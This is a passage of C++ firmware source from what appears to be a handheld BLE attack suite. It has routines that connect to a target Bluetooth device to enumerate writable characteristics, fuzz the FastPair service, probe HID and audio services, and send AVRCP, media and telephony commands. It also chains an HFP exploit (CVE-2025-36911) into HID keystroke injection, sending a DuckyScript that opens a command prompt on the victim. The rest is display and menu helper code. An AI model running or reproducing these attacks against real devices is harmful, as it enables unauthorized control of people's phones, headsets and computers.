        lines.push_back("Device Info: " + String(profile.hasDeviceInfo ? "YES" : "NO"));

        int writableCount = 0;
        for (auto &ch : profile.characteristics)
            if (ch.canWrite) writableCount++;
        lines.push_back("Writable chars: " + String(writableCount));
    } else {
        lines.push_back("Failed to connect for profiling");
    }

    cleanup.disable();
    showDeviceInfoScreen("DEVICE PROFILE", lines, TFT_BLUE, TFT_WHITE);
}

void runWriteAccessTest(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    if (!confirmAttack("Test write access on all characteristics?")) return;

    String connectionMethod = "";
    NimBLEClient *pClient = attemptConnectionWithStrategies(target, connectionMethod);
    if (!pClient) {
        showAttackResult(false, "Failed to connect");
        return;
    }

    BLEStateManager::registerClient(pClient);
    showAttackProgress("Connected! Testing write access...", TFT_GREEN);

    std::vector<String> writeableChars;
    const std::vector<NimBLERemoteService *> &services = pClient->getServices(true);
    for (auto &service : services) {
        const std::vector<NimBLERemoteCharacteristic *> &chars = service->getCharacteristics(true);
        for (auto &ch : chars) {
            if (ch->canWrite()) {
                String uuidStr = String(service->getUUID().toString().c_str());
                String charUuid = String(ch->getUUID().toString().c_str());
                writeableChars.push_back(uuidStr + " -> " + charUuid);
            }
        }
    }

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    cleanup.disable();

    if (!writeableChars.empty()) {
        std::vector<String> lines;
        lines.push_back("WRITABLE CHARACTERISTICS:");
        lines.push_back("Connection: " + connectionMethod);
        lines.push_back("Found: " + String(writeableChars.size()));

        for (int i = 0; i < std::min(5, (int)writeableChars.size()); i++) lines.push_back(writeableChars[i]);

        if (writeableChars.size() > 5)
            lines.push_back("... and " + String(writeableChars.size() - 5) + " more");

        showDeviceInfoScreen("WRITE ACCESS TEST", lines, TFT_BLUE, TFT_WHITE);
    } else {
        showAttackResult(false, "No writable characteristics found");
    }
}

void runProtocolFuzzer(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    if (!confirmAttack("Fuzz BLE protocol with random data?")) return;

    String connectionMethod = "";
    NimBLEClient *pClient = attemptConnectionWithStrategies(target, connectionMethod);
    if (!pClient) {
        showAttackResult(false, "Failed to connect");
        return;
    }

    BLEStateManager::registerClient(pClient);
    showAttackProgress("Connected! Fuzzing protocol...", TFT_GREEN);

    NimBLERemoteService *pService = pClient->getService(NimBLEUUID((uint16_t)0xFE2C));
    if (!pService) {
        showAttackResult(false, "No FastPair service found");
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        return;
    }

    NimBLERemoteCharacteristic *pChar = nullptr;
    const std::vector<NimBLERemoteCharacteristic *> &chars = pService->getCharacteristics(true);
    for (auto &ch : chars) {
        if (ch->canWrite()) {
            pChar = ch;
            break;
        }
    }

    if (!pChar) {
        showAttackResult(false, "No writable characteristic");
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        return;
    }

    bool anySent = false;
    for (int i = 0; i < 10; i++) {
        uint8_t fuzzPacket[64];
        switch (i % 4) {
            case 0: memset(fuzzPacket, 0xFF, sizeof(fuzzPacket)); break;
            case 1: memset(fuzzPacket, 0x00, sizeof(fuzzPacket)); break;
            case 2:
                for (int j = 0; j < sizeof(fuzzPacket); j++) fuzzPacket[j] = random(256);
                break;
            case 3:
                fuzzPacket[0] = 0x00;
                memset(&fuzzPacket[1], 0x41, sizeof(fuzzPacket) - 1);
                break;
        }
        bool sent = pChar->writeValue(fuzzPacket, sizeof(fuzzPacket), true);
        if (sent) anySent = true;
        delay(100);
    }

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    cleanup.disable();

    if (anySent) showAttackResult(true, "Fuzzing completed!");
    else showAttackResult(false, "Fuzzing failed");
}

void runHIDTest(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    if (!confirmAttack("Test HID (Keyboard/Mouse) capabilities?")) return;

    String connectionMethod = "";
    NimBLEClient *pClient = attemptConnectionWithStrategies(target, connectionMethod);
    if (!pClient) {
        showAttackResult(false, "Failed to connect");
        return;
    }

    BLEStateManager::registerClient(pClient);
    showAttackProgress("Connected! Testing HID services...", TFT_GREEN);

    std::vector<String> hidServices;
    const std::vector<NimBLERemoteService *> &services = pClient->getServices(true);
    for (auto &service : services) {
        String uuidStr = String(service->getUUID().toString().c_str());

        if (uuidStr.indexOf("1812") != -1 || uuidStr.indexOf("1813") != -1 || uuidStr.indexOf("1814") != -1 ||
            uuidStr.indexOf("2a4a") != -1 || uuidStr.indexOf("2a4b") != -1 || uuidStr.indexOf("2a4d") != -1) {
            hidServices.push_back(uuidStr + " - HID Service");
        }

        const std::vector<NimBLERemoteCharacteristic *> &chars = service->getCharacteristics(true);
        for (auto &ch : chars) {
            String charUuid = String(ch->getUUID().toString().c_str());
            if (charUuid.indexOf("2a4d") != -1 || charUuid.indexOf("2a22") != -1 ||
                charUuid.indexOf("2a32") != -1) {
                hidServices.push_back("  -> " + charUuid);
            }
        }
    }

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    cleanup.disable();

    if (!hidServices.empty()) {
        std::vector<String> lines;
        lines.push_back("HID SERVICES FOUND:");
        lines.push_back("Connection: " + connectionMethod);
        for (int i = 0; i < std::min(6, (int)hidServices.size()); i++) lines.push_back(hidServices[i]);
        if (hidServices.size() > 6) lines.push_back("... and " + String(hidServices.size() - 6) + " more");
        showDeviceInfoScreen("HID TEST RESULTS", lines, TFT_DARKGREEN, TFT_WHITE);
    } else {
        showAttackResult(false, "No HID services found");
    }
}

void runAudioControlTest(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    const int AUDIO_TESTS = 4;
    const char *audioTestNames[] = {
        "Test AVRCP Service", "Test Media Control", "Test Telephony", "Test All Audio"
    };

    int selectedTest = 0;
    int lastSelected = -1;
    bool exitSubmenu = false;

    while (!exitSubmenu) {
        if (selectedTest != lastSelected) {
            tft.fillScreen(bruceConfig.bgColor);
            TouchFooter();
            tft.drawRect(5, 5, tftWidth - 10, tftHeight - 10, TFT_WHITE);

            tft.setTextColor(TFT_WHITE, bruceConfig.bgColor);
            tft.setTextSize(FM);
            tft.setCursor((tftWidth - tft.textWidth("AUDIO CONTROL TEST")) / 2, 15);
            tft.print("AUDIO CONTROL TEST");
            tft.setTextSize(FP);

            tft.setTextColor(TFT_WHITE, bruceConfig.bgColor);
            tft.setCursor(20, 60);
            tft.println("Select Audio Test:");

            int maxTests = std::min(AUDIO_TESTS, 5);
            int testHeight = 35, startY = 90;

            for (int i = 0; i < maxTests; i++) {
                int yPos = startY + (i * testHeight);
                if (yPos + testHeight > tftHeight - 45) break;

                String displayName = audioTestNames[i];
                if (displayName.length() > 28) displayName = displayName.substring(0, 25) + "...";

                if (i == selectedTest) {
                    tft.fillRoundRect(30, yPos, tftWidth - 60, testHeight - 5, 5, TFT_WHITE);
                    tft.setTextColor(TFT_BLACK, TFT_WHITE);
                    tft.setCursor(40, yPos + 10);
                    tft.print("> ");
                } else {
                    tft.fillRoundRect(30, yPos, tftWidth - 60, testHeight - 5, 5, TFT_DARKGREY);
                    tft.setTextColor(TFT_WHITE, TFT_DARKGREY);
                    tft.setCursor(40, yPos + 10);
                    tft.print("  ");
                }
                tft.print(displayName);
            }

            tft.setTextColor(TFT_GREEN, bruceConfig.bgColor);
            tft.setCursor(20, tftHeight - 30);
            tft.print("SEL: Select  PREV/NEXT: Navigate");
            tft.setCursor(20, tftHeight - 20);
            tft.print("ESC: Back");

            lastSelected = selectedTest;
        }

        if (check(EscPress)) {
            exitSubmenu = true;
        } else if (check(PrevPress)) {
            selectedTest = (selectedTest > 0) ? selectedTest - 1 : AUDIO_TESTS - 1;
            delay(150);
        } else if (check(NextPress)) {
            selectedTest = (selectedTest < AUDIO_TESTS - 1) ? selectedTest + 1 : 0;
            delay(150);
        } else if (check(SelPress)) {
            executeAudioTest(selectedTest, target);
            exitSubmenu = true;
        }
        delay(50);
    }
    cleanup.disable();
}

void executeAudioTest(int testIndex, NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    String connectionMethod = "";
    NimBLEClient *pClient = attemptConnectionWithStrategies(target, connectionMethod);
    if (!pClient) {
        showAttackResult(false, "Failed to connect");
        return;
    }

    BLEStateManager::registerClient(pClient);

    AudioAttackService audioAttack;
    switch (testIndex) {
        case 0: {
            showAttackProgress("Testing AVRCP service...", TFT_WHITE);
            if (pClient->discoverAttributes()) {
                NimBLERemoteService *pService = pClient->getService(NimBLEUUID((uint16_t)0x110E));
                if (pService) {
                    bool ok = audioAttack.attackAVRCP(pService);
                    showAttackResult(ok, ok ? "AVRCP command accepted" : "AVRCP command rejected");
                } else showAttackResult(false, "No AVRCP service found");
            }
            break;
        }
        case 1: {
            showAttackProgress("Testing Media Control...", TFT_WHITE);
            if (pClient->discoverAttributes()) {
                NimBLERemoteService *pService = pClient->getService(NimBLEUUID((uint16_t)0x1843));
                if (pService) {
                    bool ok = audioAttack.attackAudioMedia(pService);
                    showAttackResult(ok, ok ? "Media command accepted" : "Media command rejected");
                } else showAttackResult(false, "No Media service found");
            }
            break;
        }
        case 2: {
            showAttackProgress("Testing Telephony...", TFT_WHITE);
            if (pClient->discoverAttributes()) {
                NimBLERemoteService *pService = pClient->getService(NimBLEUUID((uint16_t)0x1124));
                if (pService) {
                    bool ok = audioAttack.attackTelephony(pService);
                    showAttackResult(ok, ok ? "Telephony command accepted" : "Telephony command rejected");
                } else showAttackResult(false, "No Telephony service found");
            }
            break;
        }
        case 3: {
            showAttackProgress("Testing all audio services...", TFT_WHITE);
            bool ok = audioAttack.executeAudioAttack(target);
            showAttackResult(ok, ok ? "Audio services accepted a command" : "No audio command accepted");
            break;
        }
    }
    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    cleanup.disable();
}

void runHFPHIDPivotAttack(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    if (!confirmAttack("Execute HFP → HID pivot attack?")) return;

    HFPExploitEngine hfp;
    showAttackProgress("Testing HFP vulnerability...", TFT_WHITE);

    if (hfp.testCVE202536911(target)) {
        showAttackProgress("HFP service exposed. Connecting...", TFT_GREEN);

        if (hfp.establishHFPConnection(target)) {
            showAttackProgress("HFP connected! Pivoting to HID...", TFT_CYAN);

            HIDAttackServiceClass hidAttack;
            bool hidSuccess = hidAttack.injectKeystrokes(target);

            if (hidSuccess) {
                showAttackProgress("HID access confirmed! Running DuckyScript...", TFT_BLUE);
                HIDDuckyService ducky;
                String defaultScript = "GUI r\nDELAY 500\nSTRING cmd\nDELAY 300\nENTER";
                bool scriptSuccess = ducky.injectDuckyScript(target, defaultScript);

                cleanup.disable();

                if (scriptSuccess) showAttackResult(true, "HFP->HID: writes accepted");
                else showAttackResult(false, "HID pivot worked but script was rejected");
            } else {
                cleanup.disable();
                showAttackResult(false, "HFP worked but HID pivot failed");
            }
        } else {
            cleanup.disable();
            showAttackResult(false, "HFP test passed but connection failed");
        }
    } else {
        cleanup.disable();
        showAttackResult(false, "No HFP service (CVE-2025-36911 N/A)");
    }
}

//=============================================================================
// UI Helpers
//=============================================================================

// Wraps `text` inside the list area, measuring glyphs rather than assuming a
// 6px cell. Returns the y just past the last line drawn.
static int bleWrapText(const String &text, int x, int y, int w, int bottom) {
    tft.setTextSize(FP);
    int lh = 8 * FP + 2;
    int start = 0;
    const int len = text.length();
    while (start < len && y + lh <= bottom) {
        int end = start, lastSpace = -1;
        while (end < len) {
            if (text.charAt(end) == ' ') lastSpace = end;
            if (tft.textWidth(text.substring(start, end + 1).c_str()) > w) break;
            end++;
        }
        int cut = (end >= len) ? len : (lastSpace > start ? lastSpace : end);
        tft.drawString(text.substring(start, cut), x, y, 1);
        y += lh;
        start = (cut < len && text.charAt(cut) == ' ') ? cut + 1 : cut;
    }
    return y;
}

void showAttackProgress(const char *message, uint16_t color) {
    BleUiGeom g = bleUiGeom();
    static uint8_t spinnerPos = 0;
    static String lastMsg;
    String msg = message ? String(message) : String("");

    // Only repaint the frame when the message actually changes; the spinner
    // used to be redrawn under a full-screen clear, so it flashed instead of
    // turning.
    if (msg != lastMsg) {
        lastMsg = msg;
        drawMainBorderWithTitle("BLE Suite");
        // same reasoning as the results screen: the caller's colour is a hint,
        // not something to paint text with
        tft.setTextColor(bleSeverity(color), bruceConfig.bgColor);
        bleWrapText(msg, g.listL, g.top, g.listW - 12, g.footY - 2);
        tft.setTextColor(bleDim(), bruceConfig.bgColor);
        tft.drawString("working...", g.listL, g.footY, 1);
    }

    const char *spinner = "|/-\\";
    tft.setTextSize(FP);
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    tft.drawString(String(spinner[spinnerPos++ % 4]), g.listL + g.listW - FP * LW, g.footY, 1);
}

void showAttackResult(bool success, const char *message) {
    String msg = message ? String(message) : String(success ? "Attack successful" : "Attack failed");
    if (success) displaySuccess(msg, true);
    else displayError(msg, true);
}

bool confirmAttack(const char *targetName) {
    BleUiGeom g = bleUiGeom();
    drawMainBorderWithTitle("Confirm Attack");
    tft.setTextSize(FP);

    tft.setTextColor(bleDim(), bruceConfig.bgColor);
    tft.drawString("Target", g.listL, g.top, 1);
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    tft.drawString(bleFit(String(targetName), g.listW), g.listL, g.top + g.rowH, 1);
    if (g_selectedDevice.name.length() && !g_selectedDevice.name.equalsIgnoreCase(targetName)) {
        tft.drawString(bleFit(g_selectedDevice.name, g.listW), g.listL, g.top + 2 * g.rowH, 1);
    }

    tft.setTextColor(bleDim(), bruceConfig.bgColor);
    tft.drawString("SEL yes   NEXT/ESC no", g.listL, g.footY, 1);

    for (;;) {
        if (check(EscPress) || check(NextPress)) return false;
        if (check(SelPress)) return true;
        vTaskDelay(20 / portTICK_PERIOD_MS);
    }
}

bool requireSimpleConfirmation(const char *message) {
    BleUiGeom g = bleUiGeom();
    drawMainBorderWithTitle("Confirm");
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    bleWrapText(String(message), g.listL, g.top, g.listW - 12, g.footY - 2);

    tft.setTextSize(FP);
    tft.setTextColor(bleDim(), bruceConfig.bgColor);
    tft.drawString("SEL yes   NEXT/ESC no", g.listL, g.footY, 1);

    for (;;) {
        if (check(EscPress) || check(NextPress)) return false;
        if (check(SelPress)) return true;
        vTaskDelay(20 / portTICK_PERIOD_MS);
    }
}

int8_t showAdaptiveMessage(
    const char *line1, const char *btn1, const char *btn2, const char *btn3, uint16_t color, bool showEscHint,
    bool autoProgress
) {
    // The hint line used to be drawn with TFT_BLACK on the theme background,
    // i.e. invisible on every dark theme, and the body wrapped against a
    // hardcoded y = 140 ceiling.
    (void)showEscHint;
    int buttonCount = 0;
    if (strlen(btn1) > 0) buttonCount++;
    if (strlen(btn2) > 0) buttonCount++;
    if (strlen(btn3) > 0) buttonCount++;

    BleUiGeom g = bleUiGeom();
    const uint16_t sev = bleSeverity(color);
    const int barW = 3;
    const int textX = g.listL + barW + 4;

    drawMainBorderWithTitle("BLE Suite");
    tft.fillRect(g.listL, g.top - 2, barW, g.rows * g.rowH, sev);

    std::vector<String> rows;
    bleWrapInto(String(line1), g.listW - barW - 4, rows);
    tft.setTextSize(FP);
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    for (int i = 0; i < g.rows && i < (int)rows.size(); i++) {
        tft.drawString(rows[i], textX, g.top + i * g.rowH, 1);
    }

    String hint;
    if (buttonCount == 0) hint = autoProgress ? "" : "any key to continue";
    else if (buttonCount == 1) hint = String("SEL ") + btn1 + "   ESC cancel";
    else {
        hint = String("SEL ") + btn1 + "  NEXT " + btn2;
        if (buttonCount > 2) hint += String("  PREV ") + btn3;
        hint += "  ESC cancel";
    }
    tft.setTextColor(bleDim(), bruceConfig.bgColor);
    tft.drawString(bleFit(hint, g.listW), g.listL, g.footY, 1);

    if (buttonCount == 0 && autoProgress) {
        delay(1500);
        return 0;
    }

    for (;;) {
        if (check(EscPress)) return buttonCount == 0 ? 0 : -1;
        if (check(SelPress)) return 0;
        if (buttonCount >= 2 && check(NextPress)) return 1;
        if (buttonCount > 2 && check(PrevPress)) return 2;
        if (buttonCount == 0 && (check(NextPress) || check(PrevPress))) return 0;
        vTaskDelay(20 / portTICK_PERIOD_MS);
    }
}

void showWarningMessage(const char *message) { displayWarning(String(message), true); }

void showErrorMessage(const char *message) { displayError(String(message), true); }

void showSuccessMessage(const char *message) { displaySuccess(String(message), true); }

void showDeviceInfoScreen(
    const char *title, const std::vector<String> &lines, uint16_t bgColor, uint16_t textColor
) {
    // textColor is ignored on purpose: six call sites pass TFT_BLACK, which was
    // legible only against the solid colour this screen used to flood the panel
    // with. Body text now always uses the theme foreground, and the severity the
    // caller meant to convey moves to a marker down the left edge.
    (void)textColor;

    BleUiGeom g = bleUiGeom();
    const uint16_t sev = bleSeverity(bgColor);
    const int barW = 3;
    const int textX = g.listL + barW + 4;
    const int textW = g.listW - barW - 4;

    // Wrap everything up front so the screen can scroll instead of silently
    // dropping whatever did not fit.
    std::vector<String> rows;
    for (size_t i = 0; i < lines.size(); i++) bleWrapInto(lines[i], textW, rows);

    const int perPage = g.rows;
    int off = 0, lastOff = -1;

    drawMainBorderWithTitle(title);
    tft.fillRect(g.listL, g.top - 2, barW, perPage * g.rowH, sev);

    for (;;) {
        if (off != lastOff) {
            lastOff = off;
            tft.setTextSize(FP);
            for (int i = 0; i < perPage; i++) {
                int y = g.top + i * g.rowH;
                tft.fillRect(textX, y - 2, textW, g.rowH, bruceConfig.bgColor);
                size_t idx = (size_t)(off + i);
                if (idx >= rows.size()) continue;
                tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
                tft.drawString(rows[idx], textX, y, 1);
            }

            tft.fillRect(g.listL, g.footY, g.listW, 8 * FP, bruceConfig.bgColor);
            bool more = (int)rows.size() > perPage;
            tft.setTextColor(bleDim(), bruceConfig.bgColor);
            tft.drawString(more ? "PREV/NEXT scroll  ESC back" : "SEL / ESC back", g.listL, g.footY, 1);
            if (more) {
                int last = std::min((int)rows.size(), off + perPage);
                String pos = String(off + 1) + "-" + String(last) + "/" + String((int)rows.size());
                tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
                tft.drawRightString(pos, g.listL + g.listW, g.footY, 1);
            }
        }

        if (check(EscPress) || check(SelPress)) return;
        else if (check(PrevPress) || check(UpPress)) off = std::max(0, off - perPage);
        else if (check(NextPress) || check(DownPress)) {
            if (off + perPage < (int)rows.size()) off += perPage;
        }
        vTaskDelay(20 / portTICK_PERIOD_MS);
    }
}
#endif
